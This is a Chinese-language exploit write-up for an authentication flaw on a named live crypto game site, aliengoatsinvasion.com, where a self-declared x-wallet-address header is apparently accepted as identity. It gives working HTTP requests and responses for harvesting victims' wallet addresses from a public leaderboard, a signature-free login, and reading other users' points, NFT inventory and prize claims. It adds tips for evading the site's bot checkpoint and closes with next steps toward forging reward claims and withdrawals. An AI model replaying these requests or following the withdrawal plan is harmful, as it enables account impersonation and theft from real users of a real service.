# aliengoatsinvasion.com 钱包身份仅凭 x-wallet-address 头认证（无签名校验）

## 1. 结论
`/api/*` 钱包域路由把请求头 `x-wallet-address` 直接作为用户身份，不校验：
- 钱包签名（signMessage / ed25519）
- nonce / 一次性挑战
- 会话 Cookie / Bearer
- 地址是否属于调用方

更进一步：登录接口 `POST /api/auth/solana` 只收 `walletAddress`，不需要 `signature`/`message`，直接返回该钱包的 user 对象，且**响应不带 Set-Cookie** —— 说明"登录"只是查了一下用户，前端随后靠自填的 `x-wallet-address` 头声明身份。认证链在两端都可伪造。

因此知道任意**公开**钱包地址即可冒充该用户读写其账户数据。平台并非完全没有认证能力：`/api/referrals` 带同一头仍返回 401 `Authentication required for referrals`，属同一产品内认证实现不一致的授权缺陷。

影响面（只读，已实测）：
- `POST /api/auth/solana` —— 无签名"登录"任意已注册钱包
- `GET /api/user` —— points / referralCode / playerId / ogGoatNftCount / lastGamePlayedAt
- `GET /api/notifications`
- `GET /api/nft/my-inventory`
- `GET /api/daily-prize/status`、`GET /api/weekly-prize/status` —— 全部历史奖励 claim：claimId、targetDate、rank、agiAmount、status、**链上 txSignature**（资金面数据）

同一身份来源亦是 `prepare-claim` / `confirm-claim`、staking、duel 的调用方识别来源 —— 是后续伪造身份发起 claim/提现的重点入口，但写路径与到账未在本次验证。

## 2. 前置条件
1. 可出网访问 `https://www.aliengoatsinvasion.com`；`/api/*` 命中 Vercel Security Checkpoint 时需换出口 IP 或降低请求频率（可用浏览器 UA 提高通过率）。
2. 目标平台任意一个已知 Solana 钱包地址 —— 可从公开排行榜直接取，无需账号。

## 3. 复现请求（原始回显）

### 3.0 公开获取受害者钱包地址（匿名）
```
GET /api/leaderboard/referrals?timeframe=all HTTP/2
Host: www.aliengoatsinvasion.com
Accept: application/json
```
```
HTTP/2 200
{"leaderboard":[{"id":"efgyfsu4gmi8thor9hyet9hf","username":"3LoNmUsK",
 "walletAddress":"2bjhpp9VHhMgVzTwiNhTSybkUMyqJD46fpYeTzr9LFhw", ...}]}
```

### 3.1 无签名"登录"任意钱包（POST /api/auth/solana）
```
POST /api/auth/solana HTTP/2
Host: www.aliengoatsinvasion.com
Content-Type: application/json
User-Agent: Mozilla/5.0

{"walletAddress":"EEYbwWShrzCBHzaEijfHVmAUEpyRgLB12QidkAe2SPWc"}
```
```
HTTP/2 200
{"user":{"id":"q9w4hl5zngoseaihwa5rbjwr",
 "walletAddress":"EEYbwWShrzCBHzaEijfHVmAUEpyRgLB12QidkAe2SPWc",
 "referralCode":"SJI1VKQH","createdAt":"2026-03-15T22:17:04.228Z"}}
```
要点：请求里没有 `signature`、没有 `message`、没有 nonce；响应**无 Set-Cookie**。→ 登录环节不做所有权证明，后续身份完全由客户端自报的 header 决定。

### 3.2 冒充该钱包读取账户（核心请求）
```
GET /api/user HTTP/2
Host: www.aliengoatsinvasion.com
accept: application/json
x-wallet-address: CyQ6hfEZHajnsuCk9FVD8EnggU4bhX3HkiFBSzbUHvd3
```
```
HTTP/2 200
{"user":{"id":"xcn9yw2atd9cq06qew7l4y79","username":"slimJim",
 "points":136835,"ogGoatNftCount":4,"referralCode":"RNID437V",
 "lastGamePlayedAt":"2026-07-02T14:22:05.505Z"}}
```
（另一次实测：x-wallet-address: 2bjhpp9VHhMgVzTwiNhTSybkUMyqJD46fpYeTzr9LFhw → 200，
 {"id":"efgyfsu4gmi8thor9hyet9hf","username":"3LoNmUsK","points":21000,"playerId":106,...}）

### 3.3 阴性对照：证明唯一身份来源就是该头
```
GET /api/user HTTP/2
Host: www.aliengoatsinvasion.com
accept: application/json
```
```
HTTP/2 401
{"error":"Wallet address is required"}
```

### 3.4 对照：平台存在更强认证，只是未在本接口启用
```
GET /api/referrals HTTP/2
Host: www.aliengoatsinvasion.com
accept: application/json
x-wallet-address: <W>
```
```
HTTP/2 401
{"error":"Authentication required for referrals"}
```

### 3.5 同头扩展读面
```
GET /api/notifications    + x-wallet-address: <W> -> 200 {"notifications":[],"unreadCount":0}
GET /api/nft/my-inventory + x-wallet-address: <W> -> 200 {"success":true,"inventory":[],"method":"das"}
```

### 3.6 读取他人奖励 claim 明细（含链上 txSignature）
```
GET /api/daily-prize/status HTTP/2
Host: www.aliengoatsinvasion.com
x-wallet-address: CyQ6hfEZHajnsuCk9FVD8EnggU4bhX3HkiFBSzbUHvd3
```
```
HTTP/2 200
{"claimable":false,"claims":[],
 "recentClaimed":[{"id":"zjqxb2zvmc03am1isr6n4r9m","targetDate":"2026-07-29",
  "rank":7,"agiAmount":10491.071429,"status":"claimed",
  "txSignature":"3hdyQgdZdbC3wHj7Tcin9nwV212A6BHJf4AWysfQWf9UbWDDgskggZN8Tnue28PdGeGiipPapbUvEgu8piusjc1m"}]}
```
`/api/weekly-prize/status` 同一头同样可读。→ 攻击者能拿到他人已发放奖励的 claimId / 金额 / 链上交易签名，可直接用于链上核对与后续重放/伪造尝试。

## 4. 判据（同时成立才判定）
| 观测 | 含义 |
|---|---|
| 无头 `/api/user` → 401 `Wallet address is required` | 认证层确实存在，且身份键就是该头 |
| `POST /api/auth/solana` 无 signature/message → 200 且返回 user、无 Set-Cookie | 登录不做签名校验，身份靠自报 |
| 带头 `/api/user` → 200 且回包 `walletAddress` == 注入头，且是他人账户 | 冒充成立，非缓存/非公开数据 |
| 带头读 notifications / my-inventory → 200 | 影响面不止单接口 |
| 带头读 daily-prize/weekly-prize status → 200 返回他人 claim + txSignature | 资金面数据暴露 |
| 同头 `/api/referrals` → 401 `Authentication required for referrals` | 佐证是"实现不一致"的授权缺陷，不是全站无认证 |

## 5. 失败排查
- 返回 HTML 挑战页 / 403：Vercel Security Checkpoint，换出口 IP、加 `User-Agent`、降低频率（本机有系统代理时一律 `--noproxy '*'`，否则代理页会污染判定）。
- 401 `Wallet address is required`：头名拼错（是 `x-wallet-address`）；或经中间层被剥离。
- 401 但带了头：地址非 base58 合法、大小写错，或该地址未在该平台注册（换排行榜里另一个地址）。
- 200 但用户为 null：地址合法但平台无记录，换地址。
- `POST /api/auth/solana` 400：body 必须是 JSON 且字段名为 `walletAddress`（驼峰），不是 `wallet`/`address`。
- prize status 返回空 `recentClaimed`：该钱包确实没领过奖，换一个在排行榜上活跃的地址。

## 6. 往出金方向的下一步（未验证）
1. 在 `/api/prepare-claim`、`/api/confirm-claim`、staking、duel 上复用同一 `x-wallet-address` 头，观察是否同样不做签名校验。
2. 若写路径同样只认头，则以受害者地址/自有地址构造 claim 请求，跟踪链上落地（tx 签名、确认状态）与实际到账；**接口返回 200 不等于到账**。
3. 记录单笔/日限额与风控拒绝文案（返回的 error 字符串常直接暴露阈值）。
